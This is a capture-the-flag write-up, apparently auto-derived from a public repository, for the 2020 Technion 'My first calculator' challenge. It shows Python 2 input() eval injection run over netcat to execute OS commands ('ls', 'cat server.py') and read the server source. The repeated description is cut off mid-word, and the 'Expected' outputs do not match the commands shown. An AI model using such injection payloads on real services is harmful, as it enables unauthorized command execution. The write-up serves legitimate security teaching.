# My first calculator

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-92AD3F91FD76013B`
> Repository: Dvd848/CTFs
> Original path: 2020_Technion/My_first_calculator.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2020_Technion/My_first_calculator.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** 2020 Technion
**Difficulty:** 

## Description

I created this amazing calculator in python 2, take a look and tell me what you think

## Concept

I created this amazing calculator in python 2, take a look and tell me what you think

## Objective

Reproduce the documented solution for My first calculator and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)

## Tools

netcat, python

## Phases

### exploitation: Solution

We receive access to a Python 2 calculator: In Python 2 there are two methods to read input from the user: input and raw_input. This is what the docs say about input: Equivalent to eval(raw_input(prompt)). Warning This function is not safe from user errors! It expects a valid Python expression as input; if the input is not syntactically valid, a SyntaxError will be raised. Other exceptions may be raised if there is an error during evaluation. (On the other hand, sometimes this is exactly what yo

```bash
root@kali:/media/sf_CTFs/technion/My_first_calculator# nc ctf.cs.technion.ac.il 4012
Enter calculation: __import__('os').system('ls')
server.py
 0
```

**Expected:** root@kali:/media/sf_CTFs/technion/My_first_calculator# nc ctf.cs.technion.ac.il 4012
Enter calculation: 1+1
 2

### exploitation: Solution (command 2)

We receive access to a Python 2 calculator: In Python 2 there are two methods to read input from the user: input and raw_input. This is what the docs say about input: Equivalent to eval(raw_input(prompt)). Warning This function is not safe from user errors! It expects a valid Python expression as input; if the input is not syntactically valid, a SyntaxError will be raised. Other exceptions may be raised if there is an error during evaluation. (On the other hand, sometimes this is exactly what yo

```bash
root@kali:/media/sf_CTFs/technion/My_first_calculator# nc ctf.cs.technion.ac.il 4012
Enter calculation: __import__('os').system('cat server.py')
import sys
# <REDACTED_FLAG>

try:
        while 1:
                print("Enter calculation: "),
                sys.stdout.flush()
                calculation = input()
                print(calculation)
except:
        print("calculator turning off...")
        sys.stdout.flush()
 0
```

**Expected:** root@kali:/media/sf_CTFs/technion/My_first_calculator# nc ctf.cs.technion.ac.il 4012
Enter calculation: 1+1
 2

## Source

- Repository: `Dvd848/CTFs`
- Path: `2020_Technion/My_first_calculator.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2020_Technion/My_first_calculator.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
